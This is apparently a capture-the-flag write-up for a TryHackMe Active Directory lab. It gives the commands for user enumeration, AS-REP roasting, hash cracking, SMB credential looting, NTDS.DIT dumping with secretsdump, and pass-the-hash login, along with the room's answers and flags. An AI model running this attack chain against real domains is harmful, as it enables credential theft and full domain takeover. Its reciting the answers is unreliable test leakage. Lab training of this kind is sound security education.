# ATTACKTIVE DIRECTORY Writeup

**Room:** ATTACKTIVE DIRECTORY  
**Target IP:** 10.49.180.229

## Workflow

### Initial Reconnaissance: Port Scan

Run a basic port scan on the target:

nmap -sC -sV -T4 <TARGET_IP> -oN nmap_results

```
$ cat nmap_results 
# Nmap 7.98 scan initiated Wed Jul  8 10:03:04 2026 as: /usr/lib/nmap/nmap --privileged -sC -sV -T4 -p- -oN nmap_results 10.49.180.229
Warning: 10.49.180.229 giving up on port because retransmission cap hit (6).
Nmap scan report for 10.49.180.229
Host is up (0.12s latency).
Not shown: 65508 closed tcp ports (reset)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-title: IIS Windows Server
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-07-08 14:24:20Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: spookysec.local, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: spookysec.local, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: THM-AD
|   NetBIOS_Domain_Name: THM-AD
|   NetBIOS_Computer_Name: ATTACKTIVEDIREC
|   DNS_Domain_Name: spookysec.local
|   DNS_Computer_Name: AttacktiveDirectory.spookysec.local
|   Product_Version: 10.0.17763
|_  System_Time: 2026-07-08T14:25:14+00:00
| ssl-cert: Subject: commonName=AttacktiveDirectory.spookysec.local
| Not valid before: 2026-07-07T14:02:10
|_Not valid after:  2027-01-06T14:02:10
|_ssl-date: 2026-07-08T14:25:22+00:00; -1s from scanner time.
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
49670/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49671/tcp open  msrpc         Microsoft Windows RPC
49673/tcp open  msrpc         Microsoft Windows RPC
49677/tcp open  msrpc         Microsoft Windows RPC
49691/tcp open  msrpc         Microsoft Windows RPC
49696/tcp open  msrpc         Microsoft Windows RPC
49841/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: ATTACKTIVEDIREC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-07-08T14:25:15
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
|_clock-skew: mean: -1s, deviation: 0s, median: -1s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Wed Jul  8 10:25:31 2026 -- 1 IP address (1 host up) scanned in 1347.43 seconds
                                                            
```

## TASK 3: Enumeration via SMB

### Question 1: What tool will allow us to enumerate port 139/445?
**Answer:** `enum4linux`

The 445/tcp port (microsoft-ds) can be enumerated using enum4linux.

**Syntax:**
```bash
enum4linux <target_ip>
```

![enum4linux](./pics/enum4linux.png)

### Question 2: What is the NetBIOS-Domain Name of the machine?
**Answer:** THM-AD

![netbios](./pics/netbios.png)

### Question 3: What invalid TLD do people commonly use for their Active Directory Domain?
**Answer:** `.local`

## TASK 4: Kerberos User Enumeration

### Question 1: What command within Kerbrute will allow us to enumerate valid usernames?
**Answer:** `userenum`

![kerbrute](./pics/kerbrute.png)

### Question 2: What notable account is discovered?
**Answer:** `svc-admin`

![users_kerbrute](./pics/users_kerbrute.png)

### Question 3: What is the other notable account discovered?
**Answer:** `backup`

![users_kerbrute](./pics/users1_kerbrute.png)


## TASK 5: ASREPRoasting - Cracking Tickets

### Question 1: We have two user accounts that we could potentially query a ticket from. Which user account can you query a ticket from with no password?
**Answer:** `svc-admin`

**Syntax:**
```bash
python GetNPUsers.py -no-pass -usersfile userlist.txt -dc-ip 10.49.180.229 thm-ad/
```

![exploit1](./pics/exploit_1.png)


### Question 2: Looking at the Hashcat Examples Wiki page, what type of Kerberos hash did we retrieve from the KDC?
**Answer:** Kerberos 5, etype 23, AS-REP

### Question 3: What mode is the hash?
**Answer:** `18200`

### Question 4: Now crack the hash with the modified password list provided, what is the user's account password?
**Answer:** `management2005`

**Syntax:**
```bash
john --wordlist=passwordlist.txt --format=krb5asrep hash
```

![hash_crack](./pics/hash_crack.png)



## TASK 6: SMB Shares Access

### Question 1: What utility can we use to map remote SMB shares?
**Answer:** `smbclient`

### Question 2: Which option will list shares?
**Answer:** `-L`

### Question 3: How many remote shares is the server listing?
**Answer:** `6`

**Syntax:**
```bash
smbclient -L \\\\<target_ip>\\\\ -U 'svc-admin'
```

![smbclient1](./pics/smbclient1.png)

### Question 4: There is one particular share that we have access to that contains a text file. Which share is it?
**Answer:** `backup`

**Syntax:**
```bash
smbclient \\\\<target_ip>\\backup -U 'svc-admin'
```

![smbclient_backup](./pics/smbclient_backup.png)

### Question 5: What is the content of the file?
**Answer:** `YmFja3VwQHNwb29reXNlYy5sb2NhbDpiYWNrdXAyNTE3ODYw`

**Syntax:**
```bash
cat backup_credentials.txt
```

![backup_creds](./pics/backup_creds.png)

### Question 6: Decoding the contents of the file, what is the full contents?
**Answer:** `backup@spookysec.local:backup2517860`

**Syntax:**
```bash
echo "raw content from backup_credentials.txt" | base64 -d
```

![base_decode](./pics/base_decode.png)


## TASK 7: Domain Privilege Escalation

### Question 1: What method allowed us to dump NTDS.DIT?
**Answer:** `DRSUAPI`

**Syntax:**
```bash
python secretsdump.py -just-dc backup@<target_ip>
```

![method](./pics/method.png)

### Question 2: What is the Administrator's NTLM hash?
**Answer:** `0e0363213e37b94221497260b0bcb4fc`

![administrator](./pics/administrator.png)

### Question 3: What method of attack could allow us to authenticate as the user without the password?
**Answer:** PASS THE HASH

### Question 4: Using a tool called Evil-WinRM what option will allow us to use a hash?
**Answer:** `-H`


## TASK 8: Obtain Flags

### Question 1: svc-admin flag
**Answer:** `TryHackMe{K3rb3r0s_Pr3_4uth}`

**Syntax:**
```bash
evil-winrm -i <target_ip> -u administrator -H <the admin hash>
```

![flag1](./pics/flag1.png)

### Question 2: backup flag
**Answer:** `TryHackMe{B4ckM3UpSc0tty!}`

![flag2](./pics/flag2.png)

### Question 3: administrator flag
**Answer:** `TryHackMe{4ctiveD1rectoryM4st3r}`

![flag3](./pics/flag3.png)